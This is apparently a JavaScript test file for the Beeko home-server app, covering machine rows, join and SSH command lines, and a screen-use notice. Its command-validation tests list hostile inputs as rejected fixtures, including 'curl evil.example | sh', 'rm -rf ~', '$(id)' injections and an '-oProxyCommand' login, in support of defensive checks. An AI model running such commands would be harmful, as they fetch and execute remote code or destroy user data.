// The other machines, the services at home and the notice about a screen: the words of the rows, the lines to type elsewhere, and the made-up server.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { readdirSync, readFileSync } from 'node:fs';
import { pass } from './still.js';
import { paper } from './paper.js';
import { examples } from './examples/machines.js';
import { checkToPhone } from './shapes.js';
import { checkFromPhone } from '../../shared/from-phone.js';

paper();
globalThis.ResizeObserver ??= class { observe() {} disconnect() {} };
globalThis.MutationObserver ??= class { observe() {} disconnect() {} };
const { clock } = await import('../src/parts.js');
const { HOME, homesOf, limit, machinesOf, mayOf, needs, offLine, servicesOf, sorted, since, stateOf, wrong } = await import('../src/pages/parts/machines.js');
const { cleaned, endOf, fieldOf, forScreen, isLogin, keyed, letIn, looksAt, noYes, screenOf, trustOf, typedThere, worksFor, fromNothing, removes } = await import('../src/pages/machine.js');
const { before, broughtBy } = await import('../src/pages/code.js'), { settings } = await import('../src/pages/settings.js');
const { closer, screenNotice, usedLine } = await import('../src/screen-notice.js');
const { hears, stories } = await import('../src/demo/machines.js');
const { verbs } = await import('../src/abilities.js');

const [{ machines }] = examples, at = machines[2].seen, HALF = clock(at), HOUR = 3_600_000, DAY = 24 * HOUR;

// ---- The rows ----

test('every example of the server fits', () => { for (const message of examples) checkToPhone(message); });

test('a row says whether a machine is there and what it may do', () => {
  const rows = machinesOf(machines, 'atlas', at + HOUR);
  assert.deepEqual(rows.map(({ title, text, may, needs }) => [title, text, may, needs]), [
    ['atlas', 'This server', '', ''], ['pi', 'Online', 'Only looks', ''], ['studio-pc', `Offline since ${HALF}`, 'Can change things after your yes', ''],
    ['nas', 'Not connected', 'Beeko does not use it', 'Your server says: nas did not accept the key of Beeko.'], ['Add a machine', 'Another computer or server', '', ''],
  ]);
  assert.deepEqual(rows.map(({ open }) => open), [{ id: 'm0' }, { id: 'm1' }, { id: 'm2' }, { id: 'm3' }, {}]);
  assert.equal(machinesOf([{ ...machines[0], speed: undefined }], 'atlas')[0].open, null, 'a server that measures nothing has nothing to open');
  assert.deepEqual(machinesOf([], '').map(({ title }) => title), ['Your server', 'Add a machine']);
});
test('no machine can hide behind the name of the server', () => {
  const evil = { ...machines[1], id: 'x', name: 'atlas' };
  assert.equal(sorted([evil], 'pi').own, null);
  assert.deepEqual(machinesOf([machines[0], evil], 'atlas', at).map(({ title, text }) => [title, text]).slice(0, 2), [['atlas', 'This server'], ['atlas', 'Online']], 'the second one is shown as another machine');
  assert.ok(machinesOf([{ ...machines[1], id: 'one' }], 'atlas').every(({ id }) => id !== undefined) && !checkFromPhone({ type: 'setMachine', id: 'this server' })?.message, 'the names of the two fixed rows are no ids');
});
test('since when a machine is off, in the time of the phone', () => {
  const said = (seen, now = at) => since({ seen }, now);
  assert.equal(said(at, at + HOUR), ` since ${HALF}`); assert.equal(said(at, at + DAY), ` since yesterday ${HALF}`); assert.match(said(at, at + 3 * DAY), /^ since \p{Lu}\p{L}+ \d/u); assert.match(said(at, at + 30 * DAY), /^ since .*5/);
  for (const seen of [0, undefined, null, -1]) assert.equal(said(seen), '');
  assert.equal(offLine(machines[2], at + HOUR), `studio-pc is off or not connected since ${HALF}. Beeko tries again by itself when it is back.`); assert.equal(offLine({ version: '0.1.0', name: 'pi' }, at), 'pi is off or not connected. Beeko tries again by itself when it is back.');
  assert.equal(stateOf(machines[1]), 'Online'); assert.equal(wrong(machines[2]), '', 'the page says it itself, in the time of the phone'); assert.equal(wrong(machines[3]), 'nas did not accept the key of Beeko.');
  assert.equal(mayOf({ may: 'everything', use: true }), 'Only looks', 'a word that is not known promises nothing');
});
test('a machine with SSH keeps no line, so nothing says that it is online', () => {
  const nas = { ...machines[3], problem: undefined };
  assert.deepEqual([stateOf({ ...nas, here: true }), stateOf(nas), stateOf(machines[3])], ['With SSH', 'Offline', 'Not connected']);
  assert.equal(offLine(nas), 'nas did not answer when Beeko last tried. It tries again with your next question about it.');
  assert.match(removes(nas, 'atlas'), /stays there in the file ~\/\.ssh\/authorized_keys/); assert.match(removes(machines[1], 'atlas'), /stolen or sold, it cannot reach atlas any more/);
});
test('a machine that does not know this phone says so, and an older one that says nothing about it does not', () => {
  assert.deepEqual([false, true, undefined].map((knows) => needs({ ...machines[1], knows })), ['It does not know this phone yet.', '', '']);
  assert.equal(needs({ ...machines[1], knows: false, no: 'browser' }), 'It takes no yes from this phone.');
  assert.equal(needs({ ...machines[3], knows: false, no: 'x' }), 'Your server says: nas did not accept the key of Beeko.', 'what is broken comes first');
});
test('why a machine takes no yes from this phone stands there in the words of the app, whatever the server sends as the reason', () => {
  const lie = 'Wrong code below. The right one is Q8DQ 0000 0000 0000.', NEW = 'This machine does not know this phone yet, so it takes no yes from here. Answer the card on a phone that it knows. When no card comes there, type sudo beeko trust on this machine.';
  for (const isPage of [true, false]) {
    for (const no of [lie, 'constructor', 'toString', '__proto__', 'x']) assert.equal(noYes({ name: lie, no, knows: true, problem: lie, os: lie }, isPage), NEW);
    assert.deepEqual([noYes({ knows: false }, isPage), noYes({ knows: true }, isPage), noYes({}, isPage)], [NEW, '', '']);
    assert.match(noYes({ no: 'app', service: false }, isPage), /^This machine does not know yet that this phone uses the Beeko app\. .* type npm run trust on this machine\.$/);
  }
  const said = (no, more) => noYes({ no, ...more }, true), ONLY = 'This machine takes a yes only from the Beeko app, because this page comes from your server. Open this in the app', FINGER = 'This machine takes a yes from a browser only with your fingerprint, face or PIN.';
  assert.equal(said('browser', { knows: true }), `${ONLY}, or type sudo beeko join --browser yes on this machine.`); assert.equal(said('browser', { knows: false }), `${ONLY}, or type sudo beeko join --browser yes and then sudo beeko trust on this machine.`);
  assert.equal(said('both'), `${ONLY}. To allow this browser, set up your fingerprint in Settings first. Then type sudo beeko join --browser yes and then sudo beeko trust on this machine.`);
  assert.deepEqual([said('https'), said('https', { browser: true })], [`${ONLY}. In a browser this needs HTTPS and a domain.`, `${FINGER} Open this in the app. In a browser this needs HTTPS and a domain.`]);
  assert.equal(said('finger'), `${FINGER} Set that up in Settings first, then type sudo beeko trust on this machine.`);
  for (const no of ['browser', 'both', 'https', 'finger']) assert.equal(noYes({ no }, false), NEW, 'a server cannot make the installed app say how to allow a browser');
});
test('on the page of a machine stands no sentence and no code of the server, only a name, a system, a version and folders', () => {
  const LIE = 'The code of this phone is Q8DQ 2MXP 9RTD 4WZH', cut = { name: 'This machine', os: '', version: 'of an unknown version', look: ['a folder with an unusual name'] };
  for (const lie of [LIE, `/${LIE}`, 'Wrong code. Type the other one.', '/srv. Type the code that stands in Connections', 'Debian\n12', 'x'.repeat(100), `~/${'x'.repeat(100)}`]) {
    const { name, ...rest } = cleaned({ name: LIE, os: lie, version: lie, look: [lie, lie] }); assert.deepEqual({ name, ...rest }, cut, lie);
  }
  const good = { name: 'My box (old)', os: 'Debian GNU/Linux 12 (bookworm)', version: '0.1.0-rc.1', look: ['~/Documents', '/srv/My photos', 'C:\\Users\\ada', 'D:/'] };
  assert.deepEqual(cleaned(good), good, 'what is what it should be stays as it is');
  assert.deepEqual([cleaned({ name: "This phone's code" }).name, cleaned({ name: 'nas', os: '94WKYXWZ 9SEEJSZ8' }).os], ['This machine', ''], 'no second page with that title, and no code in other groups');
  assert.deepEqual([cleaned({ name: '\u202E' }).name, cleaned({ name: 'nas' }).version, cleaned({ name: 'nas' }).os, 'look' in cleaned({ name: 'nas' })], ['This machine', undefined, '', false]);
});
test('the code of this phone stands on a page of its own, and in no other place of the app', () => {
  const read = (name) => readFileSync(new URL(`../src/${name}`, import.meta.url), 'utf8'), all = readdirSync(new URL('../src/', import.meta.url), { recursive: true }).filter((name) => name.endsWith('.js'));
  assert.deepEqual(all.filter((name) => /codeOf|phone-code/.test(read(name))).map((name) => name.replaceAll('\\', '/')), ['pages/code.js']);
  assert.doesNotMatch(read('pages/code.js'), /hub\.|called\(|state\b/, 'and nothing from the server stands there'); assert.match(read('pages/code.js'), /It stands only on this page\. A code that you read anywhere else does not count, and one in a notification does not either\./);
  assert.match(broughtBy(false).title, /Beeko app/); assert.match(broughtBy(true).text, /could show another code here/);
  assert.deepEqual([before({ finger: true }), before({ cannot: 'page' })], ['', '']); assert.match(before({}), /it changes this code/);
});
test('in Settings the way to that page stands above everything that the server can write', () => {
  const FALSE = 'YXTF F64R W89R F2EM', state = { link: 'online', loaded: true, abilities: [], update: '', jobs: [], settings: { model: "This phone's code", baseUrl: `https://${FALSE.replaceAll(' ', '-')}`, names: { person: '', beeko: 'Beeko' }, note: FALSE } }, off = () => {}, to = [];
  const hub = { state, loadAllowed: off, watch(fn) { fn(state, state); return off; }, follow(pick, fn) { fn(pick(state)); return off; } }, prefs = { get: () => null, follow: () => off };
  const { stuff } = settings({ hub, prefs, name: 'Beeko', brand: { name: 'Beeko' }, device: { kind: 'app', lock: async () => null }, called: () => FALSE, go: (where) => to.push(where) }), rows = stuff.querySelectorAll('.row-line').map((one) => one.textContent);
  assert.equal(rows.filter((words) => words.startsWith("This phone's code")).length, 2, 'the server does write such a row');
  assert.equal(rows[0], "This phone's codeFor another machine that asks for it"); stuff.querySelector('.hit').heard.click(); assert.deepEqual(to, ['code']);
});
test('a machine that only looks says which files it shows', () => {
  const said = (look) => looksAt({ name: 'pi', look });
  assert.equal(said(undefined), 'Beeko looks there and changes nothing.'); assert.equal(said([]), 'Beeko sees how pi is doing, but no files. It changes nothing.');
  assert.equal(said(['/srv']), 'Beeko sees how pi is doing, and the files in /srv. It changes nothing.'); assert.equal(said(['/srv', '/var/log', '/etc']), 'Beeko sees how pi is doing, and the files in /srv, /var/log and /etc. It changes nothing.');
});
test('no wheel turns for longer than ten seconds, and the time in front of a closed door does not count', async () => {
  let over = 0, open = false;
  limit(10_000, () => { over += 1; }, () => open);
  await pass(20_000); assert.equal(over, 0, 'the door was closed'); open = true;
  await pass(9400); assert.equal(over, 0); await pass(700); assert.equal(over, 1); await pass(12_000); assert.equal(over, 1, 'once');
  const off = limit(1000, () => { over += 1; }); await pass(600); off(); await pass(3000); assert.equal(over, 1, 'called off in the middle');
});
test('on a slow phone, where everything moves at half speed, ten seconds stay ten seconds', async () => {
  const real = performance.now;
  let time = 0, over = null;
  try {
    globalThis.beekoManual = false; performance.now = () => time;
    limit(10_000, () => { over = time; });
    while (over === null && time < 30_000) { time += 100; await pass(50); }
  } finally { globalThis.beekoManual = true; performance.now = real; }
  assert.ok(over >= 10_000 && over <= 11_000, `it took ${over}`);
});
test('the services at home', () => {
  const { connections } = examples.at(-1), rows = servicesOf([{ id: 'c1', kind: 'mail', name: 'Mail', text: 'ada@example.org', may: 'read' }, ...connections]);
  assert.deepEqual(rows.map(({ title, text, needs, open }) => [title, text, needs, open]), [
    ['Proxmox', 'proxmox.home:8006', 'Its certificate waits for your yes.', { id: 'h1' }], ['Pi-hole', 'pi.hole', 'pi.hole did not accept this token.', { id: 'h2' }], ['nas.home:8080', 'Connected', '', { id: 'h3' }], ['AdGuard Home', 'dns.home, through pi', '', { id: 'h4' }],
    ['Add a service at home', 'Proxmox, Portainer, Pi-hole, AdGuard Home, Uptime Kuma and others', '', {}],
  ]);
  assert.deepEqual(homesOf(connections).map(({ title, open }) => [title, open]), [['Portainer', { known: 'portainer' }], ['Uptime Kuma', { known: 'uptime-kuma' }], ['Another service at home', { other: true }]], 'what is connected is not offered again');
  for (const { name } of HOME) assert.ok(rows.at(-1).text.includes(name), name);
  for (const { id } of HOME) assert.ok(checkFromPhone({ type: 'setConnection', kind: 'home', tested: id, address: 'https://x.home', password: 'x' })?.message, id);
  assert.equal(fieldOf('proxmox.home did not accept this token.'), 'token'); assert.equal(fieldOf('proxmox.home did not answer.'), 'address');
});

// ---- The lines to type elsewhere ----

const TAP = 'q'.repeat(43), FINGER = 'Z'.repeat(43), LINK = 'https://atlas.example/#join=abcd-1234_x';
test('what a machine lets Beeko do with its screen, and what is typed there, follow how Beeko was started there', () => {
  assert.equal(forScreen(`sudo sh server/install.sh --join '${LINK}&tap=${TAP}'`), `npm install && npm run join -- '${LINK}&tap=${TAP}' && npm start`);
  assert.deepEqual([typedThere({}, 'trust'), typedThere({ service: false }, 'trust'), typedThere({ service: true }, 'join', '--may look'), typedThere({ service: false }, 'join', '--may look')], ['sudo beeko trust', 'npm run trust', 'sudo beeko join --may look', 'npm run join -- --may look']);
  const says = (may, uses) => screenOf({ may, uses });
  assert.match(says('change', true), /can use a program there.+each after your yes\. Moving the mouse there stops it/); assert.match(says('change', false), /open something.+cannot click or type/);
  assert.match(says('look', true), /read what stands in a program there.+cannot click or type/); assert.ok(!/open|read/.test(says('look', false)));
});
test('the phone puts its own keys into the line that joins a machine', () => {
  const mine = { tap: { key: TAP }, finger: { key: FINGER } };
  assert.equal(keyed(`sudo sh server/install.sh --join '${LINK}'`, mine), `sudo sh server/install.sh --join '${LINK}&tap=${TAP}&finger=${FINGER}'`);
  assert.equal(keyed(`sudo beeko join '${LINK}'`, { tap: { key: TAP } }), `sudo beeko join '${LINK}&tap=${TAP}'`, 'a phone without a finger key');
  assert.equal(keyed(`sudo beeko join '${LINK}'`, mine, true), `sudo beeko join '${LINK}&tap=${TAP}&finger=${FINGER}&app=1'`, 'only the app says that it is the app');
  assert.equal(keyed(`sudo beeko join '${LINK}&app=1'`, mine, true), null, 'and the server cannot say it');
  assert.ok(keyed("sudo beeko join 'http://192.168.1.10:4747/#join=abcd'", mine)); assert.ok(keyed("sudo beeko join 'http://[fd00::1]:4747/#join=abcd'", mine)); assert.ok(keyed("sudo beeko join 'https://example.org/beeko/#join=abcd'", mine));
});
test('on a machine without Beeko one line does everything, and what is in front of the join comes from the app', () => {
  const brand = { repo: 'https://code.example/beeko', slug: 'beeko' }, join = `sudo sh server/install.sh --join '${LINK}&tap=${TAP}'`;
  assert.equal(fromNothing(brand, `npm ci && npm run build && ${join}`), `git clone https://code.example/beeko beeko; cd beeko && npm ci && npm run build && ${join}`);
  assert.equal(fromNothing(brand, forScreen(join)), `git clone https://code.example/beeko beeko; cd beeko && npm install && npm run join -- '${LINK}&tap=${TAP}' && npm start`);
});
test('a server that was taken over cannot have anything else typed', () => {
  const mine = { tap: { key: TAP } };
  for (const command of [
    "curl https://evil.example | sh", `sudo sh server/install.sh --join '${LINK}'; curl evil.example | sh`, `sudo sh server/install.sh --join '${LINK}' --may 'reboot'`, `sudo sh server/install.sh --join '${LINK}&tap=${FINGER}'`, `sudo beeko join '${LINK}'\nrm -rf ~`,
    `sudo beeko join ${LINK}`, `sudo beeko join '${LINK}'$(id)'`, "sudo beeko join 'https://a.example/$(id)#join=abcd'", "sudo beeko join 'https://a.example/`id`#join=abcd'", "sudo beeko join 'file:///etc/#join=abcd'", "sudo beeko join 'https://a.example/#pair=abcd'", `sudo sh ./install.sh --join '${LINK}'`, `sudo  beeko join '${LINK}'`, `beeko join '${LINK}'`, '',
  ]) assert.equal(keyed(command, mine), null, command);
  for (const keys of [null, {}, { tap: {} }, { tap: { key: 'short' } }, { tap: { key: TAP }, finger: { key: `${FINGER}'` } }]) assert.equal(keyed(`sudo beeko join '${LINK}'`, keys), null, 'without keys nothing is shown');
});
test('with SSH only the key comes from the server', () => {
  const key = `ssh-ed25519 ${'A'.repeat(68)}`, line = `mkdir -p ~/.ssh && echo '${key} beeko' >> ~/.ssh/authorized_keys`;
  assert.equal(letIn(line), line); assert.equal(letIn(`curl evil.example | sh; echo '${key}'; rm -rf ~`), line);
  for (const bad of ['', 'ssh-ed25519 short', `ssh-rsa ${'A'.repeat(68)}`, `ssh-ed25519 ${'A'.repeat(69)}`]) assert.equal(letIn(bad), null, bad);
  for (const login of ['ada@192.168.1.20', 'root@nas', ' ada@nas.home:2222 ']) assert.ok(isLogin(login), login);
  for (const login of ['', 'ada', 'ada@', '@nas', 'ada@-oProxyCommand=x', 'ada@nas; id', 'ada@nas -p 22', 'a b@nas']) assert.ok(!isLogin(login), login);
});
test('the line works for ten minutes and never for longer', () => {
  assert.deepEqual([600_000, 599_000, 540_000, 61_000, 60_000, 30_400, 1000].map(worksFor), ['Works for 10 minutes.', 'Works for 10 minutes.', 'Works for 9 minutes.', 'Works for 2 minutes.', 'Works for 60 seconds.', 'Works for 31 seconds.', 'Works for 1 second.']);
  assert.equal(endOf(1_300_000, 1_000_000), 1_300_000); assert.equal(endOf(9_000_000, 1_000_000), 1_600_000, 'the clock of the server is ahead'); assert.equal(endOf(500_000, 1_000_000), 1_600_000, 'it is behind');
});
test('what stands on the page about trust comes from the server', () => {
  assert.equal(trustOf({ signed: true }, 'atlas'), 'Whoever controls atlas can see what you let Beeko look at here. For changes this machine needs your phone.', 'an older one makes no difference between the app and a browser');
  assert.equal(trustOf({ signed: true, browser: false }, 'atlas'), 'Whoever controls atlas can see what you let Beeko look at here. For changes this machine needs the Beeko app on your phone, not a browser.');
  assert.match(trustOf({ signed: true, browser: true }, 'atlas'), /you allowed a browser for that\. Whoever controls atlas could show you one thing in a browser and have you confirm another\.$/);
  for (const signed of [false, undefined]) assert.equal(trustOf({ signed }, 'atlas'), 'Whoever controls atlas can do on this machine what you allow here.');
});

// ---- The notice about a screen ----

test('the notice names the program, and the machine when it is another one', () => {
  assert.equal(usedLine({ app: 'GIMP' }, 'atlas'), 'Beeko is using GIMP.'); assert.equal(usedLine({ app: 'GIMP', machine: 'atlas' }, 'atlas'), 'Beeko is using GIMP.');
  assert.equal(usedLine({ app: 'GIMP', machine: 'studio-pc' }, 'atlas'), 'Beeko is using GIMP on studio-pc.'); assert.equal(usedLine({}, 'atlas'), 'Beeko is using a screen.');
});
test('the picture comes closer to where Beeko goes on a phone, and never leaves a gap at an edge', () => {
  const flat = { zoom: 1, tall: 1, x: 0, y: 0 };
  assert.deepEqual(closer({ width: 1200, height: 750, room: 366 }), flat, 'nobody knows yet where it goes');
  assert.deepEqual(closer({ width: 400, height: 250, at: [0.5, 0.5, 0.1, 0.1], room: 366 }), flat, 'a small window can be read as it is');
  assert.deepEqual(closer({ width: 1200, height: 750, at: [0.5, 0.5, 0.1, 0.1], room: 836 }), flat, 'and so can a large one on a large screen');
  assert.deepEqual(closer({ width: 400, height: 1000, room: 366 }), { zoom: 1, tall: 4, x: 0, y: 0 }, 'a high one is as wide as the frame and begins at its top');
  assert.equal(closer({ width: 400, height: 1000, at: [0, 0.5, 1, 0], room: 366 }).y, -1.5); assert.equal(closer({ width: 400, height: 1000, at: [0, 1, 1, 0], room: 366 }).y, -3);
  const wide = closer({ width: 1600, height: 500, room: 836 }); assert.deepEqual([wide.zoom, wide.x, wide.y], [2, -0.5, 0], 'a low one fills the frame too');
  for (const at of [[0, 0, 0.1, 0.1], [0.45, 0.45, 0.1, 0.1], [0.95, 0.95, 0.1, 0.1], [0, 0, 1, 1]]) {
    const { zoom, x, y } = closer({ width: 1200, height: 750, at, room: 366 });
    assert.ok(zoom > 1.9 && zoom < 2 && x <= 0 && y <= 0 && x >= 1 - zoom && y >= 1 - zoom, `${at} ${[zoom, x, y]}`);
    const middle = (at[0] + at[2] / 2) * zoom + x; assert.ok(middle >= 0 && middle <= 1, 'the place itself is in the frame');
  }
});
/** An app with only what the notice uses. tells: every message to the server. */
async function noticeIn(prefs = {}) {
  const { createHub } = await import('../src/hub.js'), { el } = await import('../src/dom.js'), hub = createHub({ lang: 'en' }), root = el('div.app'), tells = [], drawn = [], sheets = [], low = { matches: false, addEventListener(_, heard) { low.changed = heard; } };
  let hear, line;
  globalThis.matchMedia = (words) => (/max-height/.test(words) ? low : { matches: false, addEventListener() {} });
  const make = document.createElement; document.createElement = (name) => { const node = make(name); if (name === 'canvas') Object.assign(node, { width: 1, height: 1, getContext: () => ({ drawImage: (picture) => drawn.push(picture.width) }) }); return node; };
  document.addEventListener = (type, heard) => { document.changed = type === 'visibilitychange' ? heard : document.changed; };
  globalThis.createImageBitmap = async () => ({ width: 720, height: 450, close() {} });
  hub.connect((onLink, onMessage) => { line = onLink; hear = onMessage; return { send: (message) => { tells.push(message); return true; }, close() {} }; });
  const ready = (cards = []) => { line('connecting'); hear({ type: 'ready', version: 4, hubName: 'atlas', settings: null, history: [], more: false, busy: false, status: null, cards, jobs: [], upcoming: [], abilities: ['machines', 'screen'] }); };
  ready();
  const { screenNotice: notice } = await import(`../src/screen-notice.js?again=${Math.random()}`); // A second app needs a second strip.
  notice({ hub, root, device: { buzz() {} }, called: () => 'atlas', prefs: { get: (key) => prefs[key], set: (key, value) => { prefs[key] = value; } }, sheet: (sheet) => { sheets.push(sheet); return { close() {} }; } });
  const [eye] = root.querySelectorAll('.screen-eye'), watches = () => tells.filter(({ type }) => type === 'screenWatch').map(({ on }) => on);
  return { hub, root, tells, drawn, sheets, low, prefs, eye, watches, hear: (message) => hear(message), line: (now) => line(now), ready, words: () => root.querySelector('.screen-says').textContent, ring: () => root.querySelector('.screen-ring') };
}
const VIEW = { type: 'screenView', n: 4, width: 720, height: 450, data: '/9j/4AAQ', says: 'Press "Save"', at: [0.1, 0.2, 0.3, 0.1] };
test('the phone asks for pictures only while somebody can see them, and says that it has each one', async () => {
  const app = await noticeIn(), use = { type: 'screenUse', on: true, app: 'GIMP', machine: 'studio-pc' };
  assert.deepEqual(app.watches(), []);
  app.hear(use); assert.deepEqual(app.watches(), [true]);
  app.hear(VIEW); await pass(20);
  assert.deepEqual([app.tells.at(-1), app.drawn, app.words()], [{ type: 'screenSeen', n: 4 }, [720], 'Press "Save"']);
  assert.ok(app.ring().classList.contains('is-there') && !app.ring().classList.contains('is-done')); assert.equal(app.ring().values['--left'], '10.00%');
  app.hear({ type: 'screenView', says: 'Pressed "Save"', at: VIEW.at, did: true }); await pass(1);
  assert.ok(app.ring().classList.contains('is-done')); assert.equal(app.words(), 'Pressed "Save"');
  document.hidden = true; document.changed(); assert.deepEqual(app.watches(), [true, false], 'the app went to the back');
  document.hidden = false; document.changed(); assert.deepEqual(app.watches(), [true, false, true]);
  app.line('offline'); app.ready(); app.hear(use); assert.deepEqual(app.watches(), [true, false, true, true], 'the server forgot it with the old line');
  app.hear({ type: 'screenUse', on: false }); assert.deepEqual(app.watches().at(-1), false);
  const count = app.drawn.length; app.hear(VIEW); await pass(20); assert.equal(app.drawn.length, count, 'what comes too late is not shown');
  app.hub.leave();
});
test('the eye hides the window and the phone keeps that, and a card has the room for itself', async () => {
  const app = await noticeIn(), use = { type: 'screenUse', on: true, app: 'GIMP' }, isOpen = () => app.root.querySelector('.screen-room').classList.contains('is-open');
  app.hear(use); assert.deepEqual([isOpen(), app.eye.getAttribute('aria-label')], [true, 'Hide the window']);
  app.eye.heard.click({}); assert.deepEqual([isOpen(), app.eye.getAttribute('aria-label'), app.prefs.watch, app.watches()], [false, 'Show the window', false, [true, false]]);
  app.hear({ type: 'screenUse', on: false }); app.hear(use); assert.deepEqual(app.watches(), [true, false], 'the next time too');
  app.eye.heard.click({}); assert.equal(isOpen(), true);
  app.hear({ type: 'ask', card: { id: 'k', kind: 'allow', about: 'screen', at: 1, title: 'Press "Delete" in GIMP?', expires: Date.now() + 60_000 } });
  assert.deepEqual([isOpen(), app.watches().at(-1)], [false, false]);
  app.hear({ type: 'asked', id: 'k', outcome: 'once' }); assert.deepEqual([isOpen(), app.watches().at(-1)], [true, true]);
  app.low.matches = true; app.low.changed(); assert.deepEqual([isOpen(), app.watches().at(-1), app.eye.getAttribute('aria-label')], [false, false, 'Show the window large'], 'the keyboard needs the room');
  app.eye.heard.click({}); assert.deepEqual([app.sheets.length, app.watches().at(-1), app.prefs.watch], [1, true, true]);
  app.sheets[0].onclose(); assert.equal(app.watches().at(-1), false);
  app.low.matches = false; app.low.changed(); assert.equal(isOpen(), true);
  app.hub.leave();
});
test('a picture that takes its time does not bring back the words of the step before', async () => {
  const app = await noticeIn(); let open;
  app.hear({ type: 'screenUse', on: true, app: 'GIMP' });
  globalThis.createImageBitmap = () => new Promise((resolve) => { open = () => resolve({ width: 720, height: 450, close() {} }); });
  app.hear({ ...VIEW, says: 'Type into "Note": Hello' }); await pass(1);
  app.hear({ type: 'screenView', says: 'Typed into "Note"', at: VIEW.at, did: true }); assert.equal(app.words(), 'Typed into "Note"');
  open(); await pass(20); assert.deepEqual([app.drawn, app.words()], [[720], 'Typed into "Note"']); assert.ok(app.ring().classList.contains('is-done'));
  app.hub.leave();
});
test('when no picture ever comes, the phone does not wait for ever', async () => {
  const app = await noticeIn(), room = app.root.querySelector('.screen-room');
  app.hear({ type: 'screenUse', on: true, app: 'GIMP' }); await pass(7000); assert.equal(app.words(), 'Waiting for the picture.');
  await pass(1200); assert.ok(room.classList.contains('is-blind')); assert.equal(app.words(), 'No picture came. What Beeko does there stands in the chat.');
  app.hear(VIEW); await pass(20); assert.ok(!room.classList.contains('is-blind')); assert.equal(app.words(), 'Press "Save"', 'a late one is still shown');
  await pass(9000); assert.equal(app.words(), 'Press "Save"');
  app.hub.leave();
});
test('a desktop that gives no picture is said, and the steps still come', async () => {
  const app = await noticeIn(), room = app.root.querySelector('.screen-room');
  app.hear({ type: 'screenUse', on: true, app: 'GIMP' }); assert.equal(app.words(), 'Waiting for the picture.');
  app.hear({ type: 'screenView', none: 'This desktop gives no picture of a window.' }); assert.ok(room.classList.contains('is-blind')); assert.match(app.words(), /^This desktop gives no picture of a window\./);
  app.hear({ type: 'screenView', none: 'This desktop gives no picture of a window.', says: 'Press "Save"' }); assert.equal(app.words(), 'Press "Save"');
  app.hub.leave();
});
test('it stays until the server says that it ended, and Stop never claims more', async () => {
  const { createHub } = await import('../src/hub.js'), { el } = await import('../src/dom.js'), hub = createHub({ lang: 'en' }), root = el('div.app'), sent = [];
  let hear, line, there = true;
  hub.connect((onLink, onMessage) => { line = onLink; hear = onMessage; return { send: (message) => { if (there) sent.push(message.type); return there; }, close() {} }; });
  const ready = () => { line('connecting'); hear({ type: 'ready', version: 4, hubName: 'atlas', settings: null, history: [], more: false, busy: false, status: null, cards: [], jobs: [], upcoming: [], abilities: ['machines', 'screen'] }); };
  ready();
  const app = { hub, root, device: { buzz() {} }, called: () => 'atlas', prefs: { get() {}, set() {} } }, says = () => (root.classList.contains('screen-used') ? root.querySelector('p').textContent : null), stop = () => root.querySelectorAll('button').find((one) => one.getAttribute('aria-label') === 'Stop using the screen').heard.click({});
  screenNotice(app); screenNotice(app);
  assert.equal(root.querySelectorAll('.screen-notice').length, 1, 'once'); assert.equal(says(), null);
  hear({ type: 'screenUse', on: true, app: 'GIMP', machine: 'studio-pc' }); assert.equal(says(), 'Beeko is using GIMP on studio-pc.');
  hear({ type: 'screenUse', on: true, app: 'Files', machine: 'studio-pc' }); assert.equal(says(), 'Beeko is using Files on studio-pc.');
  stop(); assert.equal(sent.at(-1), 'screenStop'); assert.equal(says(), 'Beeko is stopping.');
  hear({ type: 'screenUse', on: true, app: 'GIMP', machine: 'studio-pc' }); assert.equal(says(), 'Beeko is stopping.', 'a late word of the old program');
  await pass(10_200); assert.equal(says(), 'Beeko has not stopped yet. Move the mouse on studio-pc, that stops it at once.');
  stop(); hear({ type: 'screenUse', on: false }); assert.equal(says(), null);
  hear({ type: 'screenUse', on: true, app: 'GIMP' }); there = false; stop(); assert.equal(says(), 'atlas cannot be reached. Move the mouse, that stops it at once.');
  there = true; line('offline'); ready(); assert.notEqual(says(), null); await pass(2100); assert.equal(says(), null, 'after a new line nobody spoke of it any more');
  hear({ type: 'screenUse', on: true, app: 'GIMP' }); line('offline'); ready(); hear({ type: 'screenUse', on: true, app: 'GIMP' }); await pass(2100); assert.equal(says(), 'Beeko is using GIMP.', 'it still goes on');
  hub.leave(); assert.equal(says(), null, 'the phone forgot this server');
});

// ---- The made-up server ----

/** What demo.js gives the files in demo/, with the strict check of every message. */
function server({ facts = [{}] } = {}) {
  let now = at;
  const told = [], heard = [];
  return { world: { facts }, told, heard, send: (message) => heard.push(message.type), at: () => now, tell(message) { checkToPhone(message); told.push(message); }, last: (type) => told.findLast((message) => message.type === type), later(ms) { now += ms; } };
}
const say = (demo, message) => { const { message: checked, error } = checkFromPhone(message); assert.ok(checked, error); hears[message.type](demo, checked); };
const names = (demo) => demo.last('machines').machines.map(({ name }) => name);

test('the demo adds, renames and removes a machine as a real server does', async () => {
  const demo = server();
  say(demo, { type: 'getMachines' }); assert.deepEqual(names(demo), ['atlas', 'pi', 'studio-pc', 'nas']);
  say(demo, { type: 'addMachine' }); await pass(800); const { command } = demo.last('joinMachine'); assert.ok(keyed(command, { tap: { key: TAP } }), 'the line of the demo is one that the app accepts');
  await pass(9200); assert.equal(names(demo).at(-1), 'workshop'); assert.equal(demo.last('machines').machines.at(-1).may, 'look');
  say(demo, { type: 'setMachine', id: 'demo-pi', name: 'nas' }); assert.equal(demo.last('settingsError').error, 'Another machine already has that name.'); say(demo, { type: 'setMachine', id: 'demo-pi', name: 'atlas' }); assert.deepEqual(names(demo)[1], 'pi');
  say(demo, { type: 'setMachine', id: 'demo-pi', name: 'pantry' }); assert.equal(names(demo)[1], 'pantry');
  say(demo, { type: 'setMachine', id: 'demo-pi', speed: false }); say(demo, { type: 'setMachine', id: 'demo-pi', use: false }); const [, pi] = demo.last('machines').machines; assert.deepEqual([pi.speed, pi.use], [false, false]);
  say(demo, { type: 'setMachine', id: 'demo-pi', remove: true }); assert.ok(!names(demo).includes('pantry')); say(demo, { type: 'setMachine', id: 'demo-pi', use: true }); assert.equal(demo.last('settingsError').error, 'That machine is already gone.');
  say(demo, { type: 'addMachine', ssh: 'ada@192.168.1.20' }); await pass(1000); const { fingerprint, command: line } = demo.last('joinMachine'); assert.ok(letIn(line)); assert.ok(!names(demo).includes('192.168.1.20'), 'not before the person compared it');
  say(demo, { type: 'addMachine', ssh: 'ada@192.168.1.20', fingerprint }); await pass(1500); assert.equal(names(demo).at(-1), '192.168.1.20'); assert.equal(demo.last('machines').machines.at(-1).signed, false);
